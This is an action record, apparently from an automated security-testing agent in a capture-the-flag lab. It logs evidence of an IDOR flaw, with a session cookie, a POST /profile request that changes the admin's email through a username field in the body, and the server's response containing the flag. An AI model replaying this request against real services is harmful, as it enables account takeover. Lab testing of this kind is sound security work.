# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"IDOR 确认：test 会话 (session=eyJ1c2VybmFtZSI6InRlc3QifQ.aw7TeQ.l6x34NBnVWwyim41-Cud_bX_vZI) POST /profile，form email=attacker@evil.com\u0026username=admin，响应 200 \"Email updated successfully!flag{3bbed7f1-9d5b-4d08-bcd6-a819360ee9ea}\"。服务端信任请求体 username 字段定位目标账户，普通用户可越权修改 admin 邮箱，admin 邮箱变更成功，任务目标达成。风险已通过 cybersecurity-risk 上报。","evidence_id":"idor_admin_email_flag","identifier":"save_idor_evidence"}
```

